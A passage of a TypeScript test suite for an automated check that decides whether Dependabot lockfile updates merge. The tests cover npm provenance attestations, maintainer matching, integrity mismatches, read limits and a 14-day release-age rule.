      publish('hub', ['hub-owner'], { '1.0.0': [30, null], '1.0.1': [3, HUB, publisher] });
      answers.set(COMMITS, { status: 200, body: [commit()] });
      answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
      const result = await check();
      assert.equal(result.status, 0, result.stderr);
      assert.match(result.stdout, line);
      assert.deepEqual(keys(), [
        'GET /dep-0',
        'GET /-/npm/v1/attestations/dep-0@1.0.0',
        'GET /hub',
        'GET /-/npm/v1/attestations/hub@1.0.1',
      ]);
    });
  }

  test("leaves a new name without provenance under a consumer's version that drops its provenance to the person", async () => {
    hubWith([], []);
    publish('hub', ['hub-owner'], { '1.0.0': [30, HUB], '1.0.1': [3, null] });
    publish('dep-0', ['hub-owner'], { '1.0.0': [3, null] });
    registryAnswers.delete('GET /-/npm/v1/attestations/dep-0@1.0.0');
    answers.set(COMMITS, { status: 200, body: [commit()] });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(
      result.stdout,
      'no merge, left to the person: "hub@1.0.1" in "pnpm-lock.yaml" has no provenance where its held version 1.0.0 has it, public for 3 days; it merges from 14 days on, with a later pull request\n',
    );
  });

  test("reads a consumer's attestations once, for step 3 and for the provenance of its held version", async () => {
    hubWith([], []);
    publish('hub', ['hub-owner'], { '1.0.0': [30, HUB], '1.0.1': [3, HUB] });
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=true\n');
    assert.deepEqual(keys(), [
      'GET /dep-0',
      'GET /-/npm/v1/attestations/dep-0@1.0.0',
      'GET /hub',
      'GET /-/npm/v1/attestations/hub@1.0.1',
      'GET /-/npm/v1/attestations/hub@1.0.0',
    ]);
  });

  test('reads the attestations of a version only a publisher read names never', async () => {
    hubWith(['hub@2.0.0'], ['hub@2.0.1']);
    publish('hub', ['hub-owner'], {
      '1.0.0': [30, null],
      '1.0.1': [3, HUB],
      '2.0.0': [30, null],
      '2.0.1': [3, HUB],
    });
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=true\n');
    assert.deepEqual(keys(), [
      'GET /dep-0',
      'GET /-/npm/v1/attestations/dep-0@1.0.0',
      'GET /hub',
      'GET /-/npm/v1/attestations/hub@1.0.1',
    ]);
  });

  // `count` names move a patch, each version and its held version with provenance of one source
  // repository, so each needs two attestations reads.
  const provenanced = (count: number) => {
    const names = Array.from({ length: count }, (_, at) => `dep-${at}`);
    lockOnly(
      lockDocument(names.map(name => `${name}@1.0.0`)),
      lockDocument(names.map(name => `${name}@1.0.1`)),
    );
    for (const name of names)
      for (const version of ['1.0.0', '1.0.1']) {
        const dist = { ...packageOf(`${name}@${version}`).resolution, attestations: {} };
        registryAnswers.set(`GET /${name}/${version}`, {
          status: 200,
          body: { name, version, _npmUser: account(RELEASE), dist },
        });
        registryAnswers.set(`GET /-/npm/v1/attestations/${name}@${version}`, {
          status: 200,
          body: attestationsOf(statementOf(name, version, 'https://github.com/owner/deps')),
        });
      }
  };

  test('reads 300 attestations', async () => {
    provenanced(150);
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    const result = await check();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'merge=true\n');
    assert.equal(keys().filter(key => key.startsWith('GET /-/npm/v1/attestations/')).length, 300);
  });

  test('refuses a 301st attestations read before its request, kind ask', async () => {
    provenanced(151);
    await assertRefused(
      'ask',
      /the pull request needs more attestations than the check reads, at most 300/,
    );
    assert.equal(keys().filter(key => key.startsWith('GET /-/npm/v1/attestations/')).length, 300);
  });

  test('refuses a packument for a new publisher past 50 in all, those of the reads counted', async () => {
    const names = Array.from({ length: 49 }, (_, at) => `pub-${at}`);
    hubWith(
      names.map(name => `${name}@1.0.0`),
      names.map(name => `${name}@1.0.1`),
    );
    publish('hub', ['hub-owner'], { '1.0.0': [30, null], '1.0.1': [3, HUB] });
    for (const name of names) {
      registryAnswers.set(`GET /${name}/1.0.1`, {
        status: 200,
        body: {
          name,
          version: '1.0.1',
          _npmUser: { name: RELEASE },
          dist: packageOf(`${name}@1.0.1`).resolution,
        },
      });
      publish(name, ['owner'], { '1.0.1': [20, null, RELEASE] });
    }
    await assertRefused(
      'ask',
      /the pull request needs more packuments than the check reads, at most 50/,
    );
    assert.equal(registryRequests.filter(({ key }) => /^GET \/pub-\d+$/.test(key)).length, 48);
  });
});

describe('registryFactsOf, the time bounds', () => {
  const READ = [{ name: 'tinyps', version: '0.5.1' }];

  const bounds: [string, { request: number; reads: number }, RegExp][] = [
    ['one request takes', { request: 50, reads: 600_000 }, /got no answer within 0\.05 s/],
    ['all reads together take', { request: 30_000, reads: 50 }, /took more than 0\.05 s/],
  ];
  for (const [name, timeoutMs, reason] of bounds) {
    test(`asks for a re-run when ${name} longer than the bound`, async () => {
      registryAnswers.set('GET /tinyps', HANGS);
      const facts = await registryFactsOf(registryUrl, READ, [], timeoutMs);
      assert.ok(isRefusal(facts));
      assert.equal(facts.kind, 'retry');
      assert.match(facts.reason, reason);
    });
  }

  test('asks for a re-run when the attestations of a version its packument does not mark take longer than the bound', async () => {
    publish('tinyps', ['tinylibs-a'], { '0.5.1': [3, null] });
    registryAnswers.set('GET /-/npm/v1/attestations/tinyps@0.5.1', HANGS);
    const facts = await registryFactsOf(registryUrl, READ, [], { request: 50, reads: 600_000 });
    assert.ok(isRefusal(facts));
    assert.equal(facts.kind, 'retry');
    assert.match(
      facts.reason,
      /attestations\/tinyps@0\.5\.1 did not reach the registry or got no answer within 0\.05 s/,
    );
  });
});

describe('registryFactsOf, the provenance its facts hold', () => {
  const TIMEOUT_MS = { request: 30_000, reads: 600_000 };
  const integrityOf = (key: string) => packageOf(key).resolution.integrity;
  // A publisher read of tinyps 0.5.2 beside its held 0.5.1.
  const PUBLISHER_READ = {
    name: 'tinyps',
    version: '0.5.2',
    integrity: integrityOf('tinyps@0.5.2'),
    held: [{ version: '0.5.1', integrity: integrityOf('tinyps@0.5.1') }],
  };
  // The fields the facts hold of one version.
  const fieldsOf = (facts: Awaited<ReturnType<typeof registryFactsOf>>, version: string) => {
    assert.ok(isRefusal(facts) === false);
    return Object.keys(facts['tinyps']?.versions[version] ?? {}).sort();
  };

  test('holds a repository, null for none, only for a version a read names', async () => {
    publish('tinyps', ['tinylibs-a'], { '0.5.1': [3, null], '0.5.2': [3, null] });
    const facts = await registryFactsOf(
      registryUrl,
      [{ name: 'tinyps', version: '0.5.1' }],
      [PUBLISHER_READ],
      TIMEOUT_MS,
    );
    assert.ok(isRefusal(facts) === false);
    assert.equal(facts['tinyps']?.versions['0.5.1']?.repository, null);
    assert.deepEqual(fieldsOf(facts, '0.5.2'), ['integrity', 'publishedAt']);
  });

  test('holds no repository for a version read for its release age alone', async () => {
    publish('tinyps', ['tinylibs-a'], { '0.5.2': [3, null] });
    registryAnswers.set('GET /tinyps/0.5.1', { status: 404, body: { error: 'Not found' } });
    const facts = await registryFactsOf(registryUrl, [], [PUBLISHER_READ], TIMEOUT_MS);
    assert.deepEqual(fieldsOf(facts, '0.5.2'), ['integrity', 'publishedAt']);
  });
});

describe('verdictOf, the steps that let a dependency through', () => {
  // The moment the check judges at, and the length of a day.
  const NOW = Date.parse('2026-12-01T05:17:00Z');
  const DAY = 86_400_000;
  const PULL_REQUEST = {
    author: DEPENDABOT,
    sender: DEPENDABOT,
    base: 'main',
    head: HEAD,
    headBranch: BRANCH,
    repository: REPOSITORY,
    headRepository: REPOSITORY,
    defaultBranch: 'main',
  };
  const COMMIT = { sha: HEAD, author: DEPENDABOT, verified: true, parents: [PARENT] };
  const LOCKFILE = [{ path: 'pnpm-lock.yaml', status: 'modified' }];

  // The facts with a version manifest for each version both lockfiles hold of a name the parent
  // holds, of `PUBLISHER`, the integrity the lockfile records and no attestations marker unless the
  // facts name one, so a
  // version of a held name passes the publisher rule unless a case says otherwise. A name the facts
  // lack gets an entry of its version manifests alone.
  const withVersionManifests = (parent: string, head: string, registry: RegistryFacts) => {
    const facts = structuredClone(registry);
    const keysOf = (text: string) => Object.keys(parse(text)?.packages ?? {});
    const nameOf = (key: string) => key.slice(0, key.indexOf('@', 1));
    const held = new Set(keysOf(parent).map(nameOf));
    for (const key of [...keysOf(parent), ...keysOf(head)]) {
      const name = nameOf(key);
      if (held.has(name) === false) continue;
      const entry = (facts[name] ??= { maintainers: [], versions: {}, versionManifests: {} });
      const version = key.slice(name.length + 1);
      if (Object.hasOwn(entry.versionManifests, version) === false)
        entry.versionManifests[version] = {
          publisher: `account:${PUBLISHER}`,
          integrity: packageOf(key).resolution.integrity,
          isAttested: false,
        };
    }
    return facts;
  };
  // A security update's lockfile, judged with the registry's facts at NOW, every version of a held
  // name published by one account unless the facts say otherwise.
  const verdictOn = (parent: string, head: string, registry: RegistryFacts = {}, now = NOW) =>
    verdictOf(
      PULL_REQUEST,
      [COMMIT],
      LOCKFILE,
      [{ path: 'pnpm-lock.yaml', before: parent, after: head }],
      withVersionManifests(parent, head, registry),
      {},
      now,
    );
  // Each update a step let through, as its name, step and consumer, of a verdict that merges.
  const allowedOn = async (...args: Parameters<typeof verdictOn>) => {
    const verdict = await verdictOn(...args);
    if (verdict.merge === false) return assert.fail(verdict.reason);
    return verdict.updates.flatMap(update =>
      'allowedBy' in update ? [[update.name, update.allowedBy, update.consumer]] : [],
    );
  };
  // The reason of a verdict that leaves the pull request to the person.
  const reasonOn = async (...args: Parameters<typeof verdictOn>) => {
    const verdict = await verdictOn(...args);
    if (verdict.merge) return assert.fail('it merges');
    return verdict.reason;
  };
  // What the registry serves of one name: its maintainers, and each version published the given
  // days before NOW, to the millisecond, with the integrity the lockfile records and its
  // provenance repository, and by the publisher named, if any, with that integrity too.
  const served = (
    name: string,
    maintainers: string[],
    versions: Record<string, [days: number, repository: string | null, publisher?: string | null]>,
  ): RegistryFacts => {
    const listed = Object.entries(versions);
    return {
      [name]: {
        maintainers,
        versions: Object.fromEntries(
          listed.map(([version, [days, repository]]) => [
            version,
            {
              publishedAt: NOW - Math.round(days * DAY),
              integrity: packageOf(`${name}@${version}`).resolution.integrity,
              repository,
            },
          ]),
        ),
        versionManifests: Object.fromEntries(
          listed.flatMap(([version, [, repository, publisher]]) => {
            const { integrity } = packageOf(`${name}@${version}`).resolution;
            const isAttested = repository !== null;
            if (publisher === undefined) return [];
            return [[version, { publisher, integrity, isAttested, repository }]];
          }),
        ),
      },
    };
  };
  // The facts with one version served with another integrity than the lockfile records.
  const republished = (facts: RegistryFacts, name: string, version: string) => {
    const copy = structuredClone(facts);
    const entry = copy[name]?.versions[version];
    assert.ok(entry);
    entry.integrity = packageOf(`${name}@${version}`, 'republished').resolution.integrity;
    return copy;
  };
  // The facts with one version whose provenance was not read.
  const unread = (facts: RegistryFacts, name: string, version: string) => {
    const copy = structuredClone(facts);
    const entry = copy[name]?.versions[version];
    assert.ok(entry);
    delete entry.repository;
    return copy;
  };

  describe('held-version: a dependency at a version the parent holds', () => {
    test('lets a package that moves a patch start to depend on a held version', async () => {
      const allowed = await allowedOn(
        snapped(['vitest@4.1.2', '@vitest/coverage-v8@4.1.2'], { 'vitest@4.1.2': {} }),
        snapped(['vitest@4.1.11', '@vitest/coverage-v8@4.1.2'], {
          'vitest@4.1.11(@vitest/coverage-v8@4.1.2)': { '@vitest/coverage-v8': '4.1.2' },
        }),
      );
      assert.deepEqual(allowed, [['@vitest/coverage-v8', 'held-version', 'vitest@4.1.11']]);
    });
  });

  describe('held-name: a dependency at a minor or patch of a package the parent holds', () => {
    const BINDING = '@rolldown/binding-wasm32-wasi';
    const parent = snapped(
      [`${BINDING}@1.0.0-rc.12`, '@emnapi/core@1.9.2', '@emnapi/runtime@1.9.2'],
      {
        [`${BINDING}@1.0.0-rc.12`]: {},
      },
    );

    test('lets a package start to depend on a minor of a held package', async () => {
      const allowed = await allowedOn(
        parent,
        snapped([`${BINDING}@1.1.8`, '@emnapi/core@1.11.1', '@emnapi/runtime@1.9.2'], {
          [`${BINDING}@1.1.8`]: { '@emnapi/core': '1.11.1' },
        }),
      );
      assert.deepEqual(allowed, [['@emnapi/core', 'held-name', `${BINDING}@1.1.8`]]);
    });

    test('lets the same package start to depend on a second one', async () => {
      const allowed = await allowedOn(
        parent,
        snapped([`${BINDING}@1.1.8`, '@emnapi/core@1.11.1', '@emnapi/runtime@1.11.1'], {
          [`${BINDING}@1.1.8`]: { '@emnapi/core': '1.11.1', '@emnapi/runtime': '1.11.1' },
        }),
      );
      assert.deepEqual(allowed, [
        ['@emnapi/core', 'held-name', `${BINDING}@1.1.8`],
        ['@emnapi/runtime', 'held-name', `${BINDING}@1.1.8`],
      ]);
    });

    test('leaves a dependency at a version below every held one to the person', async () => {
      const reason = await reasonOn(
        snapped(['axios@1.14.0', 'https-proxy-agent@7.0.6'], { 'axios@1.14.0': {} }),
        snapped(['axios@1.22.0', 'https-proxy-agent@7.0.6', 'https-proxy-agent@5.0.1'], {
          'axios@1.22.0': { 'https-proxy-agent': '5.0.1' },
        }),
      );
      assert.match(reason, /"https-proxy-agent@5.0.1" moves down in "pnpm-lock.yaml"/);
    });
  });

  describe('same-maintainers: a new name of its consumer maintainers and source', () => {
    const HUMANFS_BEFORE = snapped(['@humanfs/core@0.19.1', '@humanfs/node@0.16.7'], {
      '@humanfs/core@0.19.1': {},
      '@humanfs/node@0.16.7': { '@humanfs/core': '0.19.1' },
    });
    const HUMANFS_AFTER = snapped(
      ['@humanfs/core@0.19.2', '@humanfs/node@0.16.8', '@humanfs/types@0.15.0'],
      {
        '@humanfs/core@0.19.2': { '@humanfs/types': '0.15.0' },
        '@humanfs/node@0.16.8': { '@humanfs/core': '0.19.2', '@humanfs/types': '0.15.0' },
        '@humanfs/types@0.15.0': {},
      },
    );
    const HUMANFS = {
      ...served('@humanfs/core', ['humanfs-owner'], { '0.19.2': [3, null] }),
      ...served('@humanfs/node', ['humanfs-owner'], { '0.16.8': [3, null] }),
      ...served('@humanfs/types', ['humanfs-owner'], { '0.15.0': [3, null] }),
    };

    test('lets a new name without provenance through, of one maintainer of each consumer', async () => {
      const allowed = await allowedOn(HUMANFS_BEFORE, HUMANFS_AFTER, HUMANFS);
      assert.deepEqual(allowed, [
        ['@humanfs/types', 'same-maintainers', '@humanfs/core@0.19.2'],
        ['@humanfs/types', 'same-maintainers', '@humanfs/node@0.16.8'],
      ]);
    });

    test("leaves a new name of its consumer's maintainers to the person when the registry serves it with another integrity", async () => {
      assert.equal(
        await reasonOn(
          HUMANFS_BEFORE,
          HUMANFS_AFTER,
          republished(HUMANFS, '@humanfs/types', '0.15.0'),
        ),
        `"@humanfs/core@0.19.2" starts to depend on "@humanfs/types" 0.15.0 in "pnpm-lock.yaml", a new name the registry serves with another integrity than the lockfile's`,
      );
    });

    // rolldown 1.2.15 → 1.3.1 starts to depend on its new binding, three days public; each
    // version's provenance names `repository` and `binding`, none for null.
    const ROLLDOWN = 'rolldown/rolldown';
    const BINDING = '@rolldown/binding-wasm32-wasi';
    const rolldown = (
      repository: string | null,
      owners = ['rolldown-a', 'rolldown-b'],
      binding: string | null = ROLLDOWN,
    ): [string, string, RegistryFacts] => [
      snapped(['rolldown@1.2.15'], { 'rolldown@1.2.15': {} }),
      snapped(['rolldown@1.3.1', `${BINDING}@1.3.1`], {
        'rolldown@1.3.1': { [BINDING]: '1.3.1' },
        [`${BINDING}@1.3.1`]: {},
      }),
      {
        ...served('rolldown', ['rolldown-a', 'rolldown-b', 'rolldown-c'], {
          '1.3.1': [3, repository],
        }),
        ...served(BINDING, owners, { '1.3.1': [3, binding] }),
      },
    ];

    test("lets a new name without provenance through under a consumer's version without it", async () => {
      const verdict = await verdictOn(...rolldown(null, undefined, null));
      assert.equal(verdict.merge, true);
      assert.deepEqual(verdict.merge && verdict.updates.at(-1), {
        name: BINDING,
        to: '1.3.1',
        allowedBy: 'same-maintainers',
        consumer: 'rolldown@1.3.1',
      });
    });

    test("lets a new name through whose provenance names its consumer's repository", async () => {
      const verdict = await verdictOn(...rolldown(ROLLDOWN));
      assert.equal(verdict.merge, true);
      assert.deepEqual(verdict.merge && verdict.updates.at(-1), {
        name: BINDING,
        to: '1.3.1',
        allowedBy: 'same-maintainers',
        consumer: 'rolldown@1.3.1',
        repository: ROLLDOWN,
      });
    });

    // Each refusal of the step, with what the facts show instead, in place of their whole set.
    const [ROLLDOWN_BEFORE, ROLLDOWN_AFTER, ROLLDOWN_FACTS] = rolldown(ROLLDOWN);
    const { rolldown: consumerFacts, ...bindingFacts } = ROLLDOWN_FACTS;
    const refused: [string, RegistryFacts, string][] = [
      [
        "another repository than the consumer's",
        rolldown('rolldown/rolldown-binding')[2],
        "a new name of its consumer's maintainers from another source repository, rolldown/rolldown",
      ],
      [
        'provenance where the consumer has none',
        rolldown(null)[2],
        "a new name with provenance where its consumer's version has none",
      ],
      [
        'no provenance where the consumer has it',
        rolldown(ROLLDOWN, undefined, null)[2],
        "a new name without provenance where its consumer's version has it",
      ],
      [
        "a maintainer outside the consumer's",
        rolldown(ROLLDOWN, ['rolldown-a', 'someone-else'])[2],
        'a new name of other maintainers',
      ],
      ['no maintainer at all', rolldown(ROLLDOWN, [])[2], 'a new name of other maintainers'],
      [
        "a maintainer the consumer's lists in other letters",
        rolldown(ROLLDOWN, ['Rolldown-a'])[2],
        'a new name of other maintainers',
      ],
      [
        "the consumer's version missing from the facts",
        {
          ...bindingFacts,
          rolldown: {
            maintainers: consumerFacts?.maintainers ?? [],
            versions: {},
            versionManifests: {},
          },
        },
        "a new name whose consumer's version the check holds no registry facts of",
      ],
      [
        "no provenance, and the consumer's version missing from the facts",
        {
          ...rolldown(null, undefined, null)[2],
          rolldown: {
            maintainers: consumerFacts?.maintainers ?? [],
            versions: {},
            versionManifests: {},
          },
        },
        "a new name whose consumer's version the check holds no registry facts of",
      ],
      [
        "the consumer's version served with another integrity than the lockfile's",
        republished(ROLLDOWN_FACTS, 'rolldown', '1.3.1'),
        "a new name whose consumer's version the registry serves with another integrity than the lockfile's",
      ],
      [
        "no provenance, and the consumer's version served with another integrity",
        republished(rolldown(null, undefined, null)[2], 'rolldown', '1.3.1'),
        "a new name whose consumer's version the registry serves with another integrity than the lockfile's",
      ],
      [
        "no provenance, and the consumer's version whose provenance was not read",
        unread(rolldown(null, undefined, null)[2], 'rolldown', '1.3.1'),
        "a new name whose consumer's version the check holds no registry facts of",
      ],
      [
        'its own provenance not read',
        unread(rolldown(null, undefined, null)[2], BINDING, '1.3.1'),
        'a new name whose provenance the check holds no registry facts of',
      ],
    ];
    for (const [name, registry, cause] of refused) {
      test(`leaves a new name with ${name} to the release age, which it is too young for`, async () => {
        assert.equal(
          await reasonOn(ROLLDOWN_BEFORE, ROLLDOWN_AFTER, registry),
          `"rolldown@1.3.1" starts to depend on "@rolldown/binding-wasm32-wasi" 1.3.1 in "pnpm-lock.yaml", ${cause}, public for 3 days; it merges from 14 days on, with a later pull request`,
        );
      });
    }

    test("leaves a new name under a consumer's version whose provenance was not read to the release age, through updatesOf", async () => {
      const facts = withVersionManifests(
        ROLLDOWN_BEFORE,
        ROLLDOWN_AFTER,
        unread(rolldown(null, undefined, null)[2], 'rolldown', '1.3.1'),
      );
      const changes = [{ path: 'pnpm-lock.yaml', before: ROLLDOWN_BEFORE, after: ROLLDOWN_AFTER }];
      assert.equal(
        await updatesOf(changes, facts, NOW),
        `"rolldown@1.3.1" starts to depend on "@rolldown/binding-wasm32-wasi" 1.3.1 in "pnpm-lock.yaml", a new name whose consumer's version the check holds no registry facts of, public for 3 days; it merges from 14 days on, with a later pull request`,
      );
    });

    // The facts as the reader leaves them when the registry does not know the consumer: no entry
    // of its name, its version manifests included, so verdictOf is asked without the version
    // manifests verdictOn adds.
    test("leaves a new name with the consumer's name missing from the facts to the release age, which it is too young for", async () => {
      const changes = [{ path: 'pnpm-lock.yaml', before: ROLLDOWN_BEFORE, after: ROLLDOWN_AFTER }];
      const verdict = await verdictOf(
        PULL_REQUEST,
        [COMMIT],
        LOCKFILE,
        changes,
        bindingFacts,
        {},
        NOW,
      );
      assert.deepEqual(verdict, {
        merge: false,
        reason:
          '"rolldown@1.3.1" starts to depend on "@rolldown/binding-wasm32-wasi" 1.3.1 in "pnpm-lock.yaml", a new name whose consumer "rolldown@1.3.1" the check holds no registry facts of, public for 3 days; it merges from 14 days on, with a later pull request',
      });
    });

    test('leaves a new name whose version the registry does not serve to the person', async () => {
      const { '@humanfs/types': types, ...rest } = HUMANFS;
      const registry = {
        ...rest,
        '@humanfs/types': {
          maintainers: types?.maintainers ?? [],
          versions: {},
          versionManifests: {},
        },
      };
      const reason = await reasonOn(HUMANFS_BEFORE, HUMANFS_AFTER, registry);
      assert.match(
        reason,
        /"@humanfs\/types" 0.15.0 in "pnpm-lock.yaml", a new name whose version the registry does not serve/,
      );
    });
  });

  describe('alias: a dependency as an alias of a version the parent holds', () => {
    const JSDOC_BEFORE = snapped(['eslint-plugin-jsdoc@64.3.10', '@typescript/typescript6@6.0.2'], {
      'eslint-plugin-jsdoc@64.3.10': {},
    });

    test('lets a package start to depend on an alias of a held version', async () => {
      const allowed = await allowedOn(
        JSDOC_BEFORE,
        snapped(['eslint-plugin-jsdoc@64.5.4', '@typescript/typescript6@6.0.2'], {
          'eslint-plugin-jsdoc@64.5.4': { typescript: '@typescript/typescript6@6.0.2' },
        }),
      );
      assert.deepEqual(allowed, [['typescript', 'alias', 'eslint-plugin-jsdoc@64.5.4']]);
    });

    test('lets another package start to depend on an alias of a held version', async () => {
      const allowed = await allowedOn(
        snapped(['@typescript-eslint/typescript-estree@8.70.0', 'typescript@7.0.2'], {
          '@typescript-eslint/typescript-estree@8.70.0': {},
        }),
        snapped(['@typescript-eslint/typescript-estree@8.74.0', 'typescript@7.0.2'], {
          '@typescript-eslint/typescript-estree@8.74.0': {
            '@typescript/native': 'typescript@7.0.2',
          },
        }),
      );
      assert.deepEqual(allowed, [
        ['@typescript/native', 'alias', '@typescript-eslint/typescript-estree@8.74.0'],
      ]);
    });

    test('leaves an alias of a version the parent does not hold to the person', async () => {
      const reason = await reasonOn(
        JSDOC_BEFORE,
        snapped(['eslint-plugin-jsdoc@64.5.4', '@typescript/typescript6@6.0.3'], {
          'eslint-plugin-jsdoc@64.5.4': { typescript: '@typescript/typescript6@6.0.3' },
        }),
      );
      assert.match(
        reason,
        /^"eslint-plugin-jsdoc@64.5.4" starts to depend on "typescript" @typescript\/typescript6@6.0.3 in "pnpm-lock.yaml"$/,
      );
    });
  });

  describe('consumer-move: a move outside ^from under a consumer that moves', () => {
    const moved: [string, string, string, string, string, string][] = [
      ['a major', 'eslint', '10.14.0', '10.15.0', 'minimatch', '10.2.6 11.0.9'],
      [
        'a prerelease',
        'wrangler',
        '4.171.0',
        '4.171.1',
        'miniflare',
        '5.20261201.0-beta 5.20261203.0-beta',
      ],
      ['a 0.x minor', 'rolldown', '1.2.15', '1.2.16', '@oxc-project/types', '0.155.0 0.156.0'],
    ];
    for (const [kind, consumer, from, to, name, versions] of moved) {
      test(`lets ${kind} of a dependency through under a package that moves a minor or patch`, async () => {
        const [old, next] = versions.split(' ');
        const allowed = await allowedOn(
          snapped([`${consumer}@${from}`, `${name}@${old}`], {
            [`${consumer}@${from}`]: { [name]: old ?? '' },
          }),
          snapped([`${consumer}@${to}`, `${name}@${next}`], {
            [`${consumer}@${to}`]: { [name]: next ?? '' },
          }),
        );
        assert.deepEqual(allowed, [[name, 'consumer-move', `${consumer}@${to}`]]);
      });
    }

    // a 1.0.0 → 1.0.1 moves d to 2.0.0; of the two parent snapshots of a@1.0.0, one had d 1.0.0, a
    // major below, and the other a second value, in either order of the parent's keys.
    const paired = (first: string, second: string) =>
      snapped(['a@1.0.0', 'd@1.0.0', 'd@3.0.0', 'p@1.0.0', 'p@2.0.0', 'x@3.0.0'], {
        [`a@1.0.0(p@${first === '1.0.0' ? '1.0.0' : '2.0.0'})`]: { d: first },
        [`a@1.0.0(p@${second === '1.0.0' ? '1.0.0' : '2.0.0'})`]: { d: second },
      });
    const PAIRED_AFTER = snapped(['a@1.0.1', 'd@1.0.0', 'd@2.0.0', 'd@3.0.0', 'x@3.0.0'], {
      'a@1.0.1(p@1.0.0)': { d: '2.0.0' },
    });
    const disagreeing: [string, string, string, string][] = [
      ['a major, then a move down', '1.0.0', '3.0.0', '"d" 3.0.0 → 2.0.0 moves down'],
      ['a move down, then a major', '3.0.0', '1.0.0', '"d" 3.0.0 → 2.0.0 moves down'],
      [
        'a major, then an alias',
        '1.0.0',
        'x@3.0.0',
        '"d" x@3.0.0 → 2.0.0 is no move between registry versions',
      ],
    ];
    for (const [name, first, second, refusal] of disagreeing) {
      test(`leaves a dependency whose paired snapshots give ${name} to the person`, async () => {
        assert.equal(
          await reasonOn(paired(first, second), PAIRED_AFTER),
          `${refusal} in the snapshot "a@1.0.1(p@1.0.0)" of "pnpm-lock.yaml"`,
        );
      });
    }

    test('leaves a dependency that moves a major under a package that stays to the person', async () => {
      const reason = await reasonOn(
        snapped(['jest-mock@30.3.0', '@types/node@20.19.9', 'fast-uri@3.1.0'], {
          'jest-mock@30.3.0': { '@types/node': '20.19.9' },
        }),
        snapped(['jest-mock@30.3.0', '@types/node@26.6.5', 'fast-uri@3.1.9'], {
          'jest-mock@30.3.0': { '@types/node': '26.6.5' },
        }),
      );
      assert.match(
        reason,
        /^"@types\/node" 20.19.9 → 26.6.5 is "version-update:semver-major" in the snapshot "jest-mock@30.3.0" of "pnpm-lock.yaml", and "jest-mock@30.3.0" stays$/,
      );
    });

    test('leaves a direct 0.x minor to the person, as an importer is never its consumer', async () => {
      const direct = (version: string) =>
        lockDocument([`three@${version}`], {
          '.': { dependencies: { three: locked(`^${version}`, version) } },
        });
      const reason = await reasonOn(direct('0.128.0'), direct('0.187.0'));
      assert.match(
        reason,
        /^"three" 0.128.0 → 0.187.0 is "version-update:semver-major", and only minor and patch versions merge$/,
      );
    });
  });

  describe('release-age: a new name of other maintainers, 14 days public', () => {
    const ASTRO = 'withastro/astro';
    const TINYPS = 'tinylibs/tinyps';
    const astro = (version: string): [string, string] => [
      snapped(['astro@7.3.8'], { 'astro@7.3.8': {} }),
      snapped([`astro@${version}`, 'tinyps@0.5.1'], {
        [`astro@${version}`]: { tinyps: '0.5.1' },
        'tinyps@0.5.1': {},
      }),
    ];
    const registry = (version: string, days: number) => ({
      ...served('astro', ['astro-a', 'astro-b'], { [version]: [1, ASTRO] }),
      ...served('tinyps', ['tinylibs-a'], { '0.5.1': [days, TINYPS] }),
    });

    test('lets a new name through 18 days after the registry published its version', async () => {
      const verdict = await verdictOn(...astro('7.4.5'), registry('7.4.5', 18.1));
      assert.equal(verdict.merge, true);
      assert.deepEqual(verdict.merge && verdict.updates.at(-1), {
        name: 'tinyps',
        to: '0.5.1',
        allowedBy: 'release-age',
        consumer: 'astro@7.4.5',
        releaseAge: 26_064,
      });
    });

    test('lets a new name through exactly 14 days after its version was published', async () => {
      const allowed = await allowedOn(...astro('7.4.5'), registry('7.4.5', 14));
      assert.deepEqual(allowed, [['tinyps', 'release-age', 'astro@7.4.5']]);
    });

    test('lets a new name of a maintainer outside its consumer through at 15 days', async () => {
      const allowed = await allowedOn(
        snapped(['@astrojs/markdown-satteri@0.4.9', 'satteri@0.10.5'], {
          '@astrojs/markdown-satteri@0.4.9': { satteri: '0.10.5' },
          'satteri@0.10.5': {},
        }),
        snapped(
          [
            '@astrojs/markdown-satteri@0.4.10',
            'satteri@0.11.7',
            '@bruits/satteri-android-arm64@0.11.7',
          ],
          {
            '@astrojs/markdown-satteri@0.4.10': { satteri: '0.11.7' },
            'satteri@0.11.7': { '@bruits/satteri-android-arm64': '0.11.7' },
            '@bruits/satteri-android-arm64@0.11.7': {},
          },
        ),
        {
          ...served('satteri', ['bruits-a'], {
            '0.11.7': [15.3, 'bruits/satteri'],
          }),
          ...served('@bruits/satteri-android-arm64', ['bruits-a', 'bruits-b'], {
            '0.11.7': [15.3, 'bruits/satteri'],
          }),
        },
      );
      assert.deepEqual(allowed, [
        ['satteri', 'consumer-move', '@astrojs/markdown-satteri@0.4.10'],
        ['@bruits/satteri-android-arm64', 'release-age', 'satteri@0.11.7'],
      ]);
    });

    // Only a clock and a publish time that are both numbers, 14 days apart or more, let it through.
    const unpublished = registry('7.4.4', 30);
    const tinyps = unpublished['tinyps']?.versions['0.5.1'];
    if (tinyps !== undefined) tinyps.publishedAt = Number.NaN;
    const young: [string, RegistryFacts, number, string][] = [
      [
        'public for 11 days',
        registry('7.4.4', 11.1),
        NOW,
        'public for 11 days; it merges from 14 days on, with a later pull request',
      ],
      [
        'public for 14 days less 1 ms',
        registry('7.4.4', 14 - 1 / DAY),
        NOW,
        'public for 13 days; it merges from 14 days on, with a later pull request',
      ],
      [
        'published after the clock',
        registry('7.4.4', -1),
        NOW,
        "published after the check's clock",
      ],
      [
        'judged by a clock that is no number',
        registry('7.4.4', 30),
        Number.NaN,
        "and its publish time or the check's clock is no number",
      ],
      [
        'with a publish time that is no number',
        unpublished,
        NOW,
        "and its publish time or the check's clock is no number",
      ],
    ];
    for (const [name, facts, now, age] of young) {
      test(`leaves a new name ${name} to the person`, async () => {
        assert.equal(
          await reasonOn(...astro('7.4.4'), facts, now),
          `"astro@7.4.4" starts to depend on "tinyps" 0.5.1 in "pnpm-lock.yaml", a new name of other maintainers, ${age}`,
        );
      });
    }

    test('leaves a new name the registry serves with another integrity to the person', async () => {
      const facts = registry('7.4.5', 30);
